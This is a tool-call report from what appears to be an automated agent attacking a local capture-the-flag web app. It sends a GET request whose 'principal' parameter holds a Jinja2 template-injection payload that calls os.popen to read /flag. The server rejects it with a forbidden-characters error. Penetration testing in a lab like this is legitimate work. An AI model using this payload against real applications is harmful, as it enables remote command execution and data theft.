# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_dict_globals_escape
- **Call ID**: 3JD4dwyO3MWQ6uLbOAJ3PLxHq72

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(dict.__init__.__globals__.__builtins__.__import__('os').popen('cat /flag').read())%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (420 bytes):
GET /total_loan_payments?principal=%7B%25print%28dict.__init__.__globals__.__builtins__.__import__%28%27os%27%29.popen%28%27cat+%2Fflag%27%29.read%28%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 182ns, connect: 191.071µs, server: 3.551606ms, total: 4.099591ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] request packet [size:420] saved to /home/djx/yakit-projects/temp/http-request-2799366009.txt
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-2778904658.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 03:06:35 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
